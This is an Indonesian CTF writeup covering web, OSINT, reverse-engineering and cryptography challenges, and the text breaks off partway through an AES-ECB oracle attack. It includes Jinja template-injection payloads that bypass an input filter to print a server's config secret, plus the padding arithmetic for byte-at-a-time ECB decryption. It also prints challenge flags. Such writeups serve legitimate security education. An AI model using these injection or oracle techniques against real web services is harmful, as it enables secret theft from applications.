---
title: CTF Cyan Academy 2026
summary: Competition Writeup Cyan Academy
cardSummary: Challenge walkthroughs from web exploitation to reverse engineering and forensics.
cover: ./CyanAcademy2026/screenshot-01.png
coverAlt: Cyan Academic Competition trophy with an atom and circuit traces
topics: [Web Exploitation, OSINT, Reverse Engineering, Cryptography, Forensics]
authorTeam: Telsec-CintaUTS
draft: false
---

# Writeup CTF Cyan Academy

Telsec-CintaUTS

![Logo Cyan Academic Competition](CyanAcademy2026/screenshot-01.png)

Dibuat oleh:

Ibnu Ziya Muhammad Syamil Aryansyah Mahendra

## Daftar Isi

- [Web Exploitation](#web-exploitation)
  - [KRS Bocor](#krs-bocor)
  - SIAKAD Sycn (tercantum di daftar isi sumber)
  - Cyan Preview (tercantum di daftar isi sumber)
- [OSINT](#osint)
  - [A Good Place to Rest](#a-good-place-to-rest)
  - Last Track (tercantum di daftar isi sumber)
  - Poor Guy (tercantum di daftar isi sumber)
- [REVERSE ENGINEERING](#reverse-engineering)
  - [Mesin Nusantara](#mesin-nusantara)
  - [Ijaza Digital](#ijaza-digital)
  - [Kunci Praktikum](#kunci-praktikum)
- [CRYPTOGRAPHY](#cryptography)
  - [Segel Transkrip](#segel-transkrip)
  - [Transkrip Nilai](#transkrip-nilai)
  - Pemilu BEM (tercantum di daftar isi sumber)
- [MISC](#misc)
  - [Notulen Rapat](#notulen-rapat)
  - [Best Move Only](#best-move-only)
  - [Katalog Perpustakaan](#katalog-perpustakaan)
  - [Pesan Kampus](#pesan-kampus)
- [FORENSIC](#forensic)
  - [Poster Ormawa](#poster-ormawa)
  - [Wifi Kampus](#wifi-kampus)
  - [Laptop Laboran](#laptop-laboran)
  - Image Expert (tercantum di daftar isi sumber)

## Web Exploitation

### KRS Bocor

Deskripsi

270 Pts

Portal KRS menyapa setiap mahasiswa dengan nama yang mereka isi sendiri. Suatu hari, sapaan itu berubah menjadi kalimat yang tidak pernah ditulis oleh siapa pun di kampus. Kategori: Web Exploit Target: <https://krs.cac26.my.id> Flag format: CAC26{...} Author: MahMud

Petunjuk ini mengarahkan perhatian ke nilai sapaan yang berasal dari input pengguna. Jika nilai itu diperlakukan sebagai template, bukan sekadar teks, ekspresi template bisa saja dievaluasi di server.

![Screenshot 02](CyanAcademy2026/screenshot-02.png)

Ini memastikan input nama menjadi bagian dari halaman yang dikembalikan server. Belum membuktikan SSTI, tetapi memberi lokasi yang tepat untuk menguji dugaan dari petunjuk.

![Screenshot 03](CyanAcademy2026/screenshot-03.png)

Kirim sebagai nama mahasiswa. Server menjawab HTTP 400 dengan Nama tidak valid. dan keterangan Gunakan format nama biasa. Hasil itu berarti bentuk ekspresi kurung kurawal ganda ditolak oleh validasi input. Jadi, uji ini sendiri tidak menunjukkan bahwa SSTI tidak ada; ia hanya menunjukkan bahwa bentuk payload tersebut terhalang filter. Hindari langsung menyimpulkan aplikasi aman dari satu payload yang gagal.

![Screenshot 04](CyanAcademy2026/screenshot-04.png)

**PAYLOAD**

{{7*7}}

menghasilkan HTTP 400 dengan pesan Template tidak valid. Pesan ini berbeda dari Nama tidak valid. dan mengisyaratkan bahwa aplikasi memiliki pemeriksaan khusus untuk sintaks template. Namun, tag yang tidak valid belum membuktikan apakah tag blok yang sah dieksekusi.

![Screenshot 05](CyanAcademy2026/screenshot-05.png)

**PAYLOAD**

```text
{% if 1 == 1 %}Teks uji{% endif %}
```

Inilah bukti utama SSTI. server mengevaluasi kondisi 1 == 1 , lalu hanya menampilkan isi cabang yang benar. Input nama tidak lagi diperlakukan sebagai teks biasa. Perbedaan dengan uji sebelumnya penting: kurung kurawal ganda ditolak oleh validasi, sedangkan tag blok {% ... %} yang valid lolos dan dievaluasi.

Setelah terbukti tag blok dievaluasi, periksa konteks template secara bertahap menggunakan kondisi yang hanya menghasilkan YES atau NO:

**PAYLOAD**

```text
{% if config is defined %}YES{% else %}NO{% endif %}
```

Hasilnya YES , jadi objek config tersedia di konteks template. Lalu cek kunci flag tanpa mencetak isinya:

**PAYLOAD**

```text
{% if config.get('FLAG') %}YES{% else %}NO{% endif %}
```

Hasilnya juga YES . Ini menunjukkan config\['FLAG'\] ada dan bernilai truthy. Pengujian ini sengaja hanya memeriksa keberadaan nilai, bukan membaca file, menjalankan perintah, atau mengubah data.

Sintaks ekspresi tag {{ x }} masih terkena filter yang sama. Sebagai gantinya, Jinja mendukung print dalam challenge ini. Uji satu karakter pertama dari string flag:

**PAYLOAD**

```text
{%for x in config['FLAG']%}{%if loop.index0==0%}{%print x%}{%endif%}{%endfor%}
```

![Screenshot 06](CyanAcademy2026/screenshot-06.png)

Sapaan menampilkan C . Ini mengonfirmasi dua hal: nilai konfigurasi yang ditemukan dapat diiterasi sebagai string, dan tanpa memakai sintaks {% print x %} dapat mengeluarkan nilai dari template {{ ... }} yang ditolak.

Setelah mekanisme cetak teruji pada satu karakter, hapus kondisi indeks agar template mencetak setiap karakter string secara berurutan. Kirim payload tersebut sebagai nilai nama pada /rapor. Hasil yang tampil adalah FLAG

**PAYLOAD**

```text
{%for x in config['FLAG']%}{%print x%}{%endfor%}
```

![Screenshot 07](CyanAcademy2026/screenshot-07.png)

**PAYLOAD**

```text
{%for x in config['FLAG']%}{%print x%}{%endfor%}
```

**FLAG**

```text
CAC26{sst1_krs_t3rbuk4}
```

## OSINT

### A Good Place to Rest

Deskripsi

290 Pts

Where is this? Format flag : CAC26{LocalPlusCode\_City/Village\_Country} Example : CAC26{67X9+9A\_Bandung\_Indonesia}

![Screenshot 08](CyanAcademy2026/screenshot-08.png)

Diberikan sebuah foto seperti ini, kita mulai dengan gunakan google lens untuk mencari lokasinya kurang lebih ada dimana:

![Screenshot 09](CyanAcademy2026/screenshot-09.png)

Setelah itu kita cek lokasinya di google maps, dan dibagian bawah kita bisa menemukan kode plus serta desa dan negara dari lokasi tersebut:

![Screenshot 10](CyanAcademy2026/screenshot-10.png)

**FLAG**

```text
CAC26{45V4+WV_Hongsand_Norwegia}
```

## REVERSE ENGINEERING

### Mesin Nusantara

Deskripsi

240 Pts

Laboratorium Nusantara punya mesin tua yang tidak lagi dipakai. Mesin itu masih menyala, tetapi hanya mau bicara kepada orang yang tahu bahasa internalnya.

File: mesin\_nusantara Flag format: CAC26{...} Author: MahMud

[Download File Chall](<https://ctf.cac26.my.id/files/e0fa4a4cea1f48bfc2ae5d4717127e39/mesin_nusantara?token=eyJ1c2VyX2lkIjo5OSwidGVhbV9pZCI6MjgsImZpbGVfaWQiOjV9.awGuxw.Hp9F-Xj59YSUqIeI0fHEStZbc3s>)

**file mesin\_nusantara**

```text
mesin_nusantara: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2,
BuildID[sha1]=119a2ef07feeef05980857c4753c699b2a45f10e, for GNU/Linux 3.2.0, stripped
```

Saya perlu mengetahui format file sebelum melakukan analisis. Hasil tersebut menunjukkan bahwa file merupakan executable Linux berarsitektur 64-bit dengan format ELF. Selain itu, binary berstatus stripped. Artinya, sebagian informasi simbol dan nama fungsi asli sudah dihilangkan. Karena itu, saya tidak bisa mengandalkan nama fungsi asli untuk memahami program. Saya perlu membaca instruksi assembly atau hasil dekompilasi.

Setelah mengetahui bahwa file merupakan ELF, saya membuka binary menggunakan Tools Online Decompiler Exploler dan menjalankan proses analisis. Saya kemudian mencari fungsi utama program. Dari hasil dekompilasi, terdapat fungsi:

**Ghidra**

```text
undefined8 FUN_001011ce(int param_1,long param_2)
```

Fungsi ini terlihat sebagai bagian utama yang menangani input dan proses validasi.

![Screenshot 11](CyanAcademy2026/screenshot-11.png)

Dari kode tersebut, saya mengetahui bahwa program memiliki tiga ketentuan: 1.Panjang input harus 31 karakter. 2.Input harus diawali CAC26{. 3.Karakter terakhir harus }.

Karena panjang keseluruhan flag adalah 31 karakter dan prefix beserta suffix sudah diketahui, maka panjang isi flag adalah 24 karakter.

**Bentuk flag yang harus dicari**

```text
CAC26{????????????????????????}
```

Sebelum membongkar algoritma internal, saya harus memahami format input yang diterima program. Dengan demikian, saya bisa membedakan kesalahan format flag dengan kesalahan hasil validasi algoritma. Ketika membaca fungsi utama lebih lanjut, saya menemukan beberapa variabel yang menarik:

**Ghidra**

```text
byte local_f0 [8];
local_e8 = 0;
local_e0 = 0;
local_d8 = 0;
local_d0 = 0;
local_c8 = 0;
local_c0 = 0;
local_b8 = 0;
local_b0 = 0;
memcpy(&local_e8, auStack_a2, 0x18);
```

Dari bagian tersebut, saya mengetahui bahwa program mempunyai delapan register berukuran satu byte dan sebuah area memori untuk menyimpan data input.

**Delapan register tersebut bisa kita anggap sebagai:**

```text
R0, R1, R2, R3, R4, R5, R6, R7
```

Fungsi ini melakukan rotasi bit ke kiri atau Rotate Left (ROL) terhadap data 8-bit.

**Saya menemukan fungsi tambahan:**

```text
uint FUN_00101189(byte param_1,byte param_2)
{
param_2 = param_2 & 7;

if (param_2 == 0) {
uVar1 = (uint)param_1;
}
else {
uVar1 =
(int)(uint)param_1 >> (8 - param_2 & 0x1f)
| (uint)param_1 << param_2;
}

return uVar1;
}
```

**Selain itu, saya menemukan operasi:**

```text
local_f0[(int)(uint)bVar1] =
(&DAT_00102020)[(int)(uint)local_f0[(int)(uint)bVar1]];
```

Bagian tersebut menunjukkan bahwa program menggunakan tabel substitusi yang berada pada alamat 0x00102020. Tabel ini merupakan S-box, yaitu tabel yang mengganti suatu nilai byte dengan nilai byte lainnya. Karena S-box memiliki pengaruh langsung terhadap hasil validasi, saya perlu mengambil isi tabel tersebut dari binary.

**Bash**

```text
readelf -S --wide mesin_nusantara
```

![Screenshot 12](CyanAcademy2026/screenshot-12.png)

Dari sini saya mengetahui bahwa section .rodata berada pada alamat virtual 0x2000 dan offset file 0x2000. Alamat yang ditampilkan Ghidra sebelumnya menggunakan image base 0x100000, sehingga alamat 0x00102020 perlu dipetakan kembali ke 0x2020. Itulah alasan perintah objdump sebelumnya tidak menampilkan data pada alamat yang diminta.

**Bash**

```text
xxd -g1 -c16 -s 0x2020 -l 0x100 mesin_nusantara
```

![Screenshot 13](CyanAcademy2026/screenshot-13.png)

Karena data yang diproses oleh VM berukuran 8-bit, terdapat 256 kemungkinan nilai byte, yaitu 0 sampai 255. Perintah tersebut mengambil 256 byte data yang merupakan tabel S-box.

**Bash**

```text
xxd -g1 -c16 -s 0x2140 -l 0x368 mesin_nusantara
```

![Screenshot 14](CyanAcademy2026/screenshot-14.png)

Dari hasil tersebut terlihat bahwa setiap instruksi memiliki panjang empat byte. Program memiliki total 0x368 / 4 = 218 instruksi. Bytecode berakhir dengan instruksi 08 00 00 00. Instruksi tersebut adalah HALT.

Setelah memperoleh seluruh bytecode, saya mulai memperhatikan pola instruksi yang berulang.

**Bagian awal bytecode**

```text
00 01 5a 00
05 00 00 00
01 00 01 00
02 00 07 00
03 00 01 00
09 00 00 00
0b 00 03 00
06 18 00 00
0a 01 00 00
07 00 6c 00
```

Saya menerjemahkannya berdasarkan opcode yang sudah ditemukan sebelumnya.

![Screenshot 15](CyanAcademy2026/screenshot-15.png)

Dari sini terlihat bahwa mesin memproses karakter pertama, kemudian membandingkan hasilnya dengan nilai target 0x6C. Setelah dibandingkan, proses tersebut berulang untuk karakter berikutnya. Untuk setiap karakter ke-i, VM menjalankan sembilan instruksi: 1.Mengambil karakter dari memori. 2.Melakukan XOR dengan register sebelumnya. 3.Menambahkan konstanta. 4.Melakukan rotasi bit ke kiri. 5.Memproses nilai melalui S-box. 6.Melakukan XOR dengan konstanta lainnya. 7.Menyimpan hasil ke memori. 8.Memperbarui register sebelumnya. 9.Membandingkan hasil dengan nilai target.

**Register R1 awalnya diisi dengan**

```text
0x5A
```

Setelah setiap karakter diproses, R1 diperbarui dengan hasil transformasi karakter tersebut.

**Dari pola bytecode saya juga menemukan rumus konstanta**

```text
ADD  = (0x07 + 0x0D * i) mod 256
ROL  = (i mod 7) + 1
XORI = (0x03 + 0x05 * i) mod 256
```

Jika setiap karakter memiliki operasi yang sama, kita tidak perlu melakukan reverse engineering terhadap masing-masing karakter secara terpisah. Cukup pahami pola pertama, lalu gunakan rumus konstanta untuk seluruh karakter.

Karena semua operasi tersebut dapat dibalikkan, saya menggunakan operasi kebalikan dengan urutan terbalik. Setelah memahami urutan operasi, saya mencoba membalikkan proses validasinya. Algoritma yang digunakan program adalah:

**Algoritma yg digunakan**

```text
Karakter → XOR dengan register sebelumnya → ADD konstanta → ROL → S-BOX → XOR konstanta →
Hasil dibandingkan dengan CMP
```

Misalkan:

x adalah karakter flag. p adalah register sebelumnya. a adalah konstanta ADD. r adalah jumlah rotasi. k adalah konstanta XORI. S adalah tabel S-box. y adalah nilai target CMP.

**Proses Aslinya**

```text
y = SBOX(ROL8(((x XOR p) + a) mod 256, r)) XOR k
```

**Untuk mendapatkan karakter aslinya, proses dibalik**

```text
v = INV_SBOX[y XOR k]
v = ROR8(v, r)
v = (v - a) mod 256
x = v XOR p
```

Setelah satu karakter ditemukan, nilai register sebelumnya diperbarui menggunakan nilai target CMP dari karakter tersebut. Hal ini penting karena setiap karakter bergantung pada hasil transformasi karakter sebelumnya.

Agar tidak menghitung 24 karakter secara manual, saya membuat script Python yang mengambil S-box dan bytecode langsung dari binary.

**solve.py**

```text
from pathlib import Path

BIN = Path("mesin_nusantara")

data = BIN.read_bytes()

# Mengambil S-box dan bytecode dari binary
sbox = data[0x2020:0x2120]
bytecode = data[0x2140:0x24a8]

if len(sbox) != 256:
raise SystemExit("Ukuran S-box tidak valid")

if len(bytecode) != 0x368:
raise SystemExit("Ukuran bytecode tidak valid")

if len(set(sbox)) != 256:
raise SystemExit("S-box bukan permutasi 256 byte")

# Membuat inverse S-box
inv_sbox = [0] * 256

for original, substituted in enumerate(sbox):
inv_sbox[substituted] = original

def rol8(x, n):
n &= 7
if n == 0:
return x
return ((x << n) | (x >> (8 - n))) & 0xff

def ror8(x, n):
n &= 7
if n == 0:
return x
return ((x >> n) | (x << (8 - n))) & 0xff

instructions = [
tuple(bytecode[i:i + 4])
for i in range(0, len(bytecode), 4)
]

if instructions[0] != (0, 1, 0x5a, 0):
raise SystemExit("Instruksi inisialisasi tidak sesuai")

targets = []
```

```text
for i in range(24):
block = instructions[1 + i * 9:1 + (i + 1) * 9]

expected = [
(5, 0, i, 0),
(1, 0, 1, 0),
(2, 0, (7 + 13 * i) & 0xff, 0),
(3, 0, (i % 7) + 1, 0),
(9, 0, 0, 0),
(11, 0, (3 + 5 * i) & 0xff, 0),
(6, 24 + i, 0, 0),
(10, 1, 0, 0),
]
if len(block) != 9:
raise SystemExit("Blok instruksi tidak lengkap")

if block[:8] != expected:
raise SystemExit(
f"Pola instruksi tidak sesuai pada karakter {i}"
)

cmp_instruction = block[8]

if cmp_instruction[0] != 7:
raise SystemExit("Instruksi CMP tidak ditemukan")

if cmp_instruction[1] != 0 or cmp_instruction[3] != 0:
raise SystemExit("Format CMP tidak sesuai")

targets.append(cmp_instruction[2])
if instructions[-1] != (8, 0, 0, 0):
raise SystemExit("Instruksi HALT tidak ditemukan")

previous = 0x5a
recovered = []

for i, target in enumerate(targets):

add_const = (7 + 13 * i) & 0xff
rotate = (i % 7) + 1
xor_const = (3 + 5 * i) & 0xff

value = inv_sbox[target ^ xor_const]

value = ror8(value, rotate)

value = (value - add_const) & 0xff

character = value ^ previous

recovered.append(character)
```

```text
previous = target

payload = bytes(recovered).decode("ascii")

previous = 0x5a

for i, character in enumerate(recovered):

value = character ^ previous

value = (
value + ((7 + 13 * i) & 0xff)
) & 0xff

value = rol8(value, (i % 7) + 1)

value = sbox[value]

value ^= (3 + 5 * i) & 0xff

assert value == targets[i], (
f"CMP gagal pada karakter {i}"
)

previous = value

flag = f"CAC26{{{payload}}}"

assert len(flag) == 31

print("S-box berhasil dibaca")
print("Bytecode berhasil dianalisis")
print("Inverse S-box berhasil dibuat")
print("Reverse calculation selesai")
print("Forward verification: 24/24 CMP matched")
print()
print("Payload:", payload)
print("FLAG:", flag)
```

**Bash**

```text
python3 solve.py
```

![Screenshot 16](CyanAcademy2026/screenshot-16.png)

Verifikasi maju menunjukkan bahwa seluruh 24 karakter menghasilkan nilai yang sama dengan target CMP di bytecode.

Setelah mendapatkan flag dari proses pembalikan algoritma, saya perlu mengujinya terhadap binary asli. Ada beberapa kemungkinan error yang perlu dipahami.

**Bash**

```text
./mesin_nusantara 'CAC26{test}'
```

**Output**

```text
Akses Ditolak
```

Input tidak memiliki panjang 31 karakter. Program langsung menghentikan proses pada pemeriksaan strlen.

**Bash**

```text
./mesin_nusantara 'XAC26{v1rtu4l_m4ch1n3_byt3c0d3}'
```

**Output**

```text
Akses ditolak
```

Panjang input sudah sesuai, tetapi prefix tidak sama dengan CAC26{. Program menolak input ketika menjalankan memcmp.

**Bash**

```text
./mesin_nusantara 'CAC26{v1rtu4l_m4ch1n3_byt3c0dX}'
```

**Output**

```text
Akses ditolak
```

Selanjutnya saya menggunakan payload dengan format benar, tetapi isinya sengaja diubah. Prefix, suffix, dan panjang sudah benar. Akan tetapi, karakter terakhir tidak menghasilkan nilai yang cocok dengan target CMP terakhir.

![Screenshot 17](CyanAcademy2026/screenshot-17.png)

Apabila hasil ini muncul pada binary asli, berarti flag berhasil melewati pemeriksaan format serta seluruh instruksi validasi VM.

**FLAG**

```text
CAC26{v1rtu4l_m4ch1n3_byt3c0d3}
```

### Ijaza Digital

Deskripsi

210 Pts

Sebuah sertifikat digital ditemukan di folder arsip. Tampilannya sempurna, tetapi ada lapisan lain yang tidak terlihat oleh mata biasa.

File: ijazah\_digital Flag format: CAC26{...} Author: MahMud

[Download File Chall](<https://ctf.cac26.my.id/files/74d1ac7f0e68dcc63b44e5bbfc3973ae/ijazah_digital?token=eyJ1c2VyX2lkIjo5OSwidGVhbV9pZCI6MjgsImZpbGVfaWQiOjZ9.awHmxg.37WExr7SgSSLksnMhM6XBFlNZQ0>)

**file ijazah\_digital**

```text
ijazah_digital: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2,
BuildID[sha1]=74d4e513647fb9f2e5e16a4ec17387e1af31c537, for GNU/Linux 3.2.0, stripped
```

Artinya, file ini merupakan executable Linux dengan arsitektur 64-bit x86-64. Setelah membuka binary menggunakan Ghidra, saya mencari fungsi utama yang menjalankan proses validasi sertifikat. Di dalam fungsi tersebut ditemukan potongan kode berikut:

Dari potongan tersebut, saya menemukan

![Screenshot 18](CyanAcademy2026/screenshot-18.png)

bahwa program meminta pengguna memasukkan sertifikat dengan panjang tertentu.

**Kemudian ditemukan kondisi**

```text
if (sVar3 == 0x20)
```

Nilai 0x20 merupakan representasi hexadecimal dari angka 32. Dengan demikian, program hanya akan melanjutkan proses validasi apabila input memiliki panjang tepat 32 byte. Informasi tersebut memberikan batasan awal untuk input yang harus dicari. Saya tidak perlu mencoba input dengan panjang sembarangan karena program sudah menentukan ukuran sertifikat yang diterima. Ada juga proses penghapusan karakter newline (\\n) dan carriage return (\\r) sebelum panjang input diperiksa.

Setelah mengetahui panjang input yang dibutuhkan, saya melanjutkan analisis terhadap bagian kode yang melakukan pengecekan sertifikat. Ditemukan bagian berikut:

**Ghidra**

```text
plVar9 = &DAT_00102060;

lVar7 = -0x61c8864680b5329b;

while (true) {
lVar5 = *plVar8;
lVar6 = 0;

do {
lVar1 = lVar6 + lVar7;
lVar6 = lVar6 + 1;

uVar4 = lVar1 + lVar5;
uVar4 = uVar4 ^ uVar4 >> 7;

lVar5 =
(uVar4 << 0xb | uVar4 >> 0x35)
+ 0x123456789abcdef0;

} while (lVar6 != 8);

if (*plVar9 != lVar5)
break;

lVar7 = lVar7 + 0x101;
plVar8++;
plVar9++;
}
```

DAT\_00102060

Variabel tersebut digunakan sebagai tempat penyimpanan nilai pembanding hasil transformasi input.

**Ghidra**

```text
objdump -s \
--start-address=0x102060 \
--stop-address=0x102080 \
./ijazah_digital
```

Namun, hasilnya hanya menampilkan informasi format ELF tanpa data yang dicari.

![Screenshot 19](CyanAcademy2026/screenshot-19.png)

**Bash**

```text
readelf -S ./ijazah_digital
```

Saya menemukan bahwa section .rodata berada pada virtual address 0x2000, dan empat nilai target dimulai dari 0x2060. Alamat yang ditampilkan Ghidra pada pseudocode tidak selalu sama dengan alamat virtual yang digunakan ketika membaca ELF secara langsung menggunakan objdump. Oleh karena itu, saya menyesuaikan alamat berdasarkan informasi section dari ELF.

**Bash**

```text
objdump -s \
--start-address=0x2060 \
--stop-address=0x2080 \
./ijazah_digital
```

![Screenshot 20](CyanAcademy2026/screenshot-20.png)

Dari hasil tersebut ditemukan 32 byte data yang menjadi target perbandingan. Karena program bekerja menggunakan tipe data 64-bit, setiap 8 byte dapat dibaca sebagai satu nilai QWORD.

**Empat nilai target yang diperoleh adalah**

```text
TARGETS = [
0xca30544b7b4cf369,
0x9ef34a35809868b9,
0xf6487654f1f13b3c,
0x3f4a0cd0b2e7bdf0
]
```

Sebelum membuat solver, saya perlu memahami urutan operasi yang dilakukan program. Input memiliki panjang 32 byte. Karena satu blok memiliki ukuran 8 byte, maka terdapat empat blok yang diproses.

![Screenshot 21](CyanAcademy2026/screenshot-21.png)

**Secara sederhana, proses validasi program dapat digambarkan sebagai berikut:**

```text
Input 32 byte → Dibagi menjadi 4 blok → Setiap blok diproses 8 putaran → Dilakukan operasi
matematika → Dibandingkan dengan 4 nilai target → Semua cocok?

YA → Sertifikat Valid                                    TIDAK → Sertifikat Tidak Valid
```

Dari sini saya mengetahui bahwa algoritma tidak perlu dipecahkan dengan brute force. Setiap operasi yang digunakan memiliki operasi kebalikan sehingga input awal dapat direkonstruksi secara matematis.

Saya membuat pendekatan inverse operation atau operasi kebalikan. Operasi yang dilakukan program dan cara membaliknya adalah:

![Screenshot 22](CyanAcademy2026/screenshot-22.png)

Hal yang perlu diperhatikan adalah urutan pembalikan harus dimulai dari operasi paling terakhir. Pada program asli, urutannya adalah:

**Flow**

```text
Tambah key
↓
XOR Shift Right 7
↓
Rotate Left 11
↓
Tambah konstanta
```

Maka ketika dibalik, urutannya menjadi:

**Flow**

```text
Kurangi konstanta
↓
Rotate Right 11
↓
Balik XOR Shift Right 7
↓
Kurangi key
```

Untuk operasi XOR-shift, saya menggunakan proses rekonstruksi bertahap dengan pergeseran 7, 14, 28, dan 56 bit. Karena seluruh operasi bekerja pada bilangan 64-bit, setiap hasil aritmetika perlu dibatasi menggunakan mask 0xFFFFFFFFFFFFFFFF.

**solve.py**

```text
import struct

MASK = (1 << 64) - 1

BASE = (-0x61c8864680b5329b) & MASK
STEP = 0x101

ADD_CONST = 0x123456789abcdef0

TARGET_BYTES = bytes.fromhex(
"69f34c7b4b5430ca"
"b9689880354af39e"
"3c3bf1f1547648f6"
"f0bde7b2d00c4a3f"
)

targets = struct.unpack("<4Q", TARGET_BYTES)
```

```text
def ror64(value, shift):
return (
(value >> shift) |
(value << (64 - shift))
) & MASK
```

```text
def undo_xor_right(value, shift):
result = value
step = shift

while step < 64:
result ^= result >> step
step *= 2

return result & MASK
def recover(targets):
recovered = b""

for block_index, target in enumerate(targets):
state = target

for round_index in reversed(range(8)):

state = (state - ADD_CONST) & MASK

state = ror64(state, 11)

state = undo_xor_right(state, 7)
```

```text
key = (
BASE +
block_index * STEP +
round_index
) & MASK

state = (state - key) & MASK

recovered += struct.pack("<Q", state)

return recovered
```

```text
result = recover(targets)

print("[+] Recovered bytes:", result)
print("[+] Recovered text:", result.decode("ascii", errors="replace"))
print("[+] Length:", len(result))
```

![Screenshot 23](CyanAcademy2026/screenshot-23.png)

Solver berhasil merekonstruksi input yang sebelumnya disembunyikan oleh algoritma validasi. Namun, saya tidak langsung menganggap hasil solver sebagai bukti akhir. Saya masih perlu mengujinya menggunakan binary asli.

![Screenshot 24](CyanAcademy2026/screenshot-24.png)

Panjang input tidak mencapai 32 byte. Program tidak melanjutkan validasi karena panjang input tidak memenuhi kondisi yang sudah ditemukan sebelumnya. Input berhasil melewati pemeriksaan panjang, tetapi setelah diproses menggunakan algoritma yang sama, hasilnya tidak cocok dengan empat nilai target yang tersimpan di dalam binary. Dua percobaan ini menunjukkan bahwa memenuhi panjang input saja tidak cukup. Isi input juga harus menghasilkan nilai yang benar setelah melalui seluruh transformasi. Dengan demikian, hasil inversi sudah berhasil diverifikasi langsung menggunakan program yang diberikan pada challenge.

**FLAG**

```text
CAC26{arx_s3rt1f1k4t_d1g1t4l_26}
```

### Kunci Praktikum

Deskripsi

160 Pts

Di meja laboratorium, sebuah berkas kecil tertinggal. Tidak ada nama pemilik, tidak ada catatan, hanya sebuah pintu kecil yang menunggu kunci yang tepat.

Diberikan sebuah file aplikasi, kita mulai dengan gunakan IDA untuk decompile dan liat pseudocodenya:

![Screenshot 25](CyanAcademy2026/screenshot-25.png)

terdapat byte\_2040, disini, kode akan memeriksa apakah setiap input kita akan sama dengan byte\_2040 setelah di XOR dengan 0X5A dan ditambahkan dengan nomor indeksnya, itu artinya kita hanya perlu mendapatkan byte\_2040 lalu XOR balik dengan 0X5A dan kurangi dengan nomor indeksnya untuk mengetahui kata kunci yang sebenarnya.

![Screenshot 26](CyanAcademy2026/screenshot-26.png)

![Screenshot 27](CyanAcademy2026/screenshot-27.png)

![Screenshot 28](CyanAcademy2026/screenshot-28.png)

**FLAG**

```text
CAC26{ch3cksum_l4b_l0l0s}
```

## CRYPTOGRAPHY

### Segel Transkrip

Deskripsi

300 Pts

Layanan segel transkrip masih menerima permintaan dari siapa saja. Di balik layanan itu, ada pesan yang selalu ikut terbawa di setiap segel.

Target: <https://segel.cac26.my.id> Flag format: CAC26{...} Author: MahMud

![Screenshot 29](CyanAcademy2026/screenshot-29.png)

Halaman utama menyebut endpoint Coba permintaan normal

**ENDPOINT**

```text
GET /api/seal?data=2026%2FIF%2F001
```

Responsnya berupa JSON:

**JSON**

```text
{"ciphertext":"e98f94a04332d56989b32c031247d88c0c01253bcdd6f228939125298eda04f85c7ff
823fbc5344664c65fe61596fef2"}
```

Nilai ciphertext berubah bila input berubah. Permintaan berulang dengan input sama menghasilkan ciphertext yang sama. Ini menunjukkan layanan deterministik; berikutnya kita perlu mencari mode blok dan susunan plaintext-nya. Alasanya kita butuh mengetahui antarmuka yang benar dan memastikan setiap uji dapat diulang. Endpoint ini tidak meminta autentikasi dan menerima input pilihan kita.

Coba input kosong dan string  A dengan panjang berbeda:

**PLAINTEXT**

```text
/api/seal?data=
/api/seal?data=A
/api/seal?data=AA
/api/seal?data=AAA
```

input kosong, satu A , dan dua A menghasilkan ciphertext 32 byte; tiga A membuatnya menjadi 48 byte. Selanjutnya, ukuran ciphertext bertambah per 16 byte. Ciphertext ditampilkan sebagai hex, jadi satu blok AES berukuran 16 byte atau 32 karakter hex. Pola ukuran menunjukkan adanya enkripsi blok dengan padding. Perubahan ukuran ini saja belum membuktikan mode ECB, untuk itu kita perlu membandingkan blok-bloknya. ukuran blok memberi petunjuk bahwa plaintext lebih panjang daripada input saja. Ada data tetap yang ikut dienkripsi. Dari titik perubahan panjang, dengan memperhitungkan awalan tetap enam byte yang ditemukan berikutnya, panjang pesan rahasia yang menempel adalah 23 byte

ECB mengenkripsi setiap blok plaintext yang sama menjadi ciphertext yang sama. Kirim rangkaian blok berulang dan pecah respons menjadi potongan 32 karakter hex:

**PLAINTEXT**

```text
/api/seal?
data=BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
```

Untuk membantu menyelaraskan blok B , gunakan input berikut:

**PLAINTEXT**

```text
/api/seal?
data=AAAAAAAAAABBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
B
```

Di sini payload-nya adalah A sebanyak 10 kali, disambung dengan B sebanyak 64 kali. Setelah ciphertext dipecah per 32 karakter hex, terlihat blok-blok berulang yang mewakili rangkaian B yang sama. Ini adalah bukti praktis bahwa layanan menggunakan ECB, bukan mode yang mengacak hasil tiap blok berdasarkan blok sebelumnya.  blok plaintext B berulang dengan hasil ciphertext yang berulang berarti setiap blok dienkripsi secara independen. Sifat ini membocorkan kesamaan data dan memungkinkan serangan chosen-plaintext.

Dari uji A\*10 + B\*64 , blok B pertama yang utuh mulai pada blok ciphertext kedua (indeks 1, dihitung dari nol). Artinya ada enam byte plaintext tetap sebelum input yang kita berikan: 6 byte awalan + 10 byte A mengisi blok pertama tepat 16 byte. Susunan plaintext yang konsisten dengan hasil uji adalah:

**PLAINTEXT**

```text
awalan tetap 6 byte + input kita + pesan rahasia 23 byte + padding
```

Untuk serangan, kita tidak harus mengetahui isi awalan itu. Kita cukup tahu panjangnya, yaitu 6 byte, agar dapat menempatkan byte pesan rahasia tepat di ujung blok. Alasan langkah ini: tanpa menghitung awalan tetap, byte yang dibandingkan berada di posisi berbeda. Itulah sebabnya percobaan ekstraksi pertama yang mengabaikan awalan hanya berhasil beberapa karakter lalu gagal.

Misalkan P = 6 adalah panjang awalan dan i adalah indeks byte rahasia yang hendak dicari. Tambahkan pad karakter A agar byte rahasia ke- i jatuh pada posisi terakhir sebuah blok

**PLAINTEXT**

```text
pad_len = 15 - ((P + i) mod 16)
pad = "A" * pad_len
blok = (P + pad_len + i) // 16
```

